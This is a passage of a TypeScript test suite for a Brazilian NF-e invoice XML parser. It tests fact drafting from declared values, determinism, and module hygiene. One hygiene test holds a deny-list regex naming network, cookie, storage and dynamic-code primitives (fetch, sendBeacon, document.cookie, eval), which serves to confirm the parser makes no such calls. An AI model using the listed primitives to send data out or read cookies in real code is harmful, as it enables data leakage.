      expect(Object.keys(d.basis).sort()).toEqual(Object.keys(d.facts).sort());
      expect(d.unresolved.sort()).toEqual((Object.keys(d.facts) as (keyof typeof d.facts)[]).filter((k) => d.facts[k] === null).sort());
    }
  });

  it("emits no CBS/IBS/IS figure: the draft has no reform-tax key and echoes no declared reform amount", () => {
    const d = draftOracleFacts(s55);
    const json = JSON.stringify(d);
    expect(json).not.toMatch(/"(cbs|ibs|vCBS|vIBS|vIS|pCBS|pIBS\w*|split_payment|penalty|multa)"/i);
    for (const declared of ["401.84", "44.65", "669.73", "74.42", "0.9000", "0.1000"]) expect(json).not.toContain(declared);
  });

  it("pre-fills only from declared values (NF-e 55 fixture)", () => {
    const d = draftOracleFacts(s55);
    // 100000.00 − 0.00 − 18000.00 − 1353.00 − 6232.00, all declared in ICMSTot: a subtraction of
    // declared amounts, not a rate applied to a base.
    expect(d.facts).toEqual({ operation_kind: "goods", net_price_ex_tax_brl: "74415.00", regime: "lucro_real", legacy_icms_or_iss_rate: "0.18", legacy_ipi_rate: "0.0975", is_export: false, lc214_reduction_pct: null, selective_tax_category: null });
    expect(d.unresolved).toEqual(["lc214_reduction_pct", "selective_tax_category"]);
    expect(d.basis.regime).toMatch(/confirme/i);
  });

  it("refuses to guess when the document is ambiguous", () => {
    const simples = draftOracleFacts(ok(parse(NFCE65)).summary);
    expect(simples.facts.regime).toBeNull();
    expect(simples.facts.legacy_icms_or_iss_rate).toBeNull();
    expect(simples.unresolved).toContain("regime");

    const mixedRates = draftOracleFacts(ok(parse(NFE55.replace("<pICMS>18.00</pICMS>", "<pICMS>12.00</pICMS>"))).summary);
    expect(mixedRates.facts.legacy_icms_or_iss_rate).toBeNull();

    const oddPis = draftOracleFacts(ok(parse(NFE55.replace(/<pPIS>1\.65<\/pPIS>/g, "<pPIS>2.10</pPIS>"))).summary);
    expect(oddPis.facts.regime).toBeNull();

    const presumido = draftOracleFacts(ok(parse(NFE55.replace(/<pPIS>1\.65<\/pPIS>/g, "<pPIS>0.65</pPIS>"))).summary);
    expect(presumido.facts.regime).toBe("lucro_presumido");

    const noTotals = draftOracleFacts(ok(parse(doc())).summary);
    expect(noTotals.facts.net_price_ex_tax_brl).toBeNull();
    expect(noTotals.facts.is_export).toBeNull();
    expect(noTotals.facts.regime).toBeNull();

    const negativeNet = draftOracleFacts(ok(parse(NFE55.replace("<vICMS>18000.00</vICMS>", "<vICMS>180000.00</vICMS>"))).summary);
    expect(negativeNet.facts.net_price_ex_tax_brl).toBeNull();

    const mixedKinds = doc({
      dets: `<det nItem="1"><prod><vProd>1.00</vProd></prod></det><det nItem="2"><prod><vProd>1.00</vProd></prod><imposto><ISSQN><vAliq>5.00</vAliq></ISSQN></imposto></det>`,
    });
    const mk = draftOracleFacts(ok(parse(mixedKinds)).summary);
    expect(mk.facts.operation_kind).toBeNull();
    expect(mk.facts.legacy_icms_or_iss_rate).toBeNull();
    expect(mk.facts.net_price_ex_tax_brl).toBeNull();
  });

  it("export and service hints follow declared fields only", () => {
    const exp = draftOracleFacts(ok(parse(doc({ ide: "<idDest>3</idDest>", prod: "<CFOP>7101</CFOP>" }))).summary);
    expect(exp.facts.is_export).toBe(true);
    const contradictory = draftOracleFacts(ok(parse(doc({ ide: "<idDest>1</idDest>", prod: "<CFOP>7101</CFOP>" }))).summary);
    expect(contradictory.facts.is_export).toBeNull();
    const service = draftOracleFacts(
      ok(
        parse(
          doc({
            imposto: "<ISSQN><vBC>100.00</vBC><vAliq>5.00</vAliq><vISSQN>5.00</vISSQN></ISSQN>",
            after: "<total><ISSQNtot><vServ>100.00</vServ><vISS>5.00</vISS><vPIS>0.65</vPIS><vCOFINS>3.00</vCOFINS></ISSQNtot></total>",
          }),
        ),
      ).summary,
    );
    expect(service.facts.operation_kind).toBe("service");
    expect(service.facts.legacy_icms_or_iss_rate).toBe("0.05");
    expect(service.facts.net_price_ex_tax_brl).toBe("91.35");
  });

  it("is pure: same summary in, same draft out, summary untouched", () => {
    const before = JSON.stringify(s55);
    const a = draftOracleFacts(s55 as NfeSummary);
    const b = draftOracleFacts(s55 as NfeSummary);
    expect(a).toEqual(b);
    expect(JSON.stringify(s55)).toBe(before);
  });
});

// ---------------------------------------------------------------------------
// 9. Determinism and module hygiene (C8)
// ---------------------------------------------------------------------------

describe("determinism", () => {
  it("same input, byte-identical result", () => {
    for (const xml of [NFE55, NFCE65, doc()]) expect(JSON.stringify(parse(xml))).toBe(JSON.stringify(parse(xml)));
  });
  it("results are independent: mutating one does not affect the next parse", () => {
    const a = ok(parse(NFE55));
    a.summary.items.length = 0;
    (a.summary.emit as { idMasked: string | null }).idMasked = "x";
    const b = ok(parse(NFE55));
    expect(b.summary.items).toHaveLength(2);
    expect(b.summary.emit.idMasked).toBe(CNPJ_MASK);
    expect(CNPJ_MASK).toBe("**.***.***/****-**");
  });
});

describe("C8/C10 — module hygiene (static scan of src/modules/nfe)", () => {
  const sources = readdirSync(MODULE_DIR)
    .filter((f) => /\.tsx?$/.test(f))
    .map((f) => [f, readFileSync(join(MODULE_DIR, f), "utf8")] as const);

  it("finds the module", () => {
    expect(sources.map(([f]) => f)).toEqual(expect.arrayContaining(["parse.ts", "xml-scan.ts", "extract.ts", "mask.ts", "money.ts", "facts-draft.ts", "dom-adapter.ts", "limits.ts", "index.ts"]));
  });

  it("no network, storage, logging, dynamic-code or HTML-sink primitive", () => {
    const banned =
      /\b(fetch|XMLHttpRequest|sendBeacon|WebSocket|EventSource|localStorage|sessionStorage|indexedDB|postMessage|console|eval|innerHTML|outerHTML|insertAdjacentHTML|dangerouslySetInnerHTML|XSLTProcessor|XMLSerializer|importNode|adoptNode|createObjectURL)\b|document\.(cookie|write)|new Function|import\(|text\/html/;
    for (const [name, src] of sources) expect(banned.exec(src)?.[0] ?? null, name).toBeNull();
  });

  it("imports nothing outside the module except React", () => {
    for (const [name, src] of sources) {
      const specs = [...src.matchAll(/(?:from|import)\s+"([^"]+)"/g)].map((m) => m[1]);
      for (const spec of specs) expect(spec === "react" || /^\.\/[A-Za-z-]+$/.test(spec), `${name}: ${spec}`).toBe(true);
    }
  });

  it("no binary-float arithmetic on document values (parser files; the .tsx picker is UI only)", () => {
    for (const [name, src] of sources.filter(([f]) => f.endsWith(".ts"))) expect(/\b(parseFloat|toFixed|Math\.round|Number\.parseFloat)\b/.exec(src)?.[0] ?? null, name).toBeNull();
  });

  it("no hard-coded reform rate or legal claim in the parser (product boundary)", () => {
    // The module may read declared pCBS/pIBS fields; it must not carry rate constants,
    // a split-payment countdown or a per-invoice penalty claim.
    const claims = /split[ -]?payment|75\s?%|0\.75\b|26[.,]5\s?%|0\.265\b|27[.,]\d+\s?%|countdown|contagem regressiva|intercepta/i;
    for (const [name, src] of sources) expect(claims.exec(src)?.[0] ?? null, name).toBeNull();
  });
});
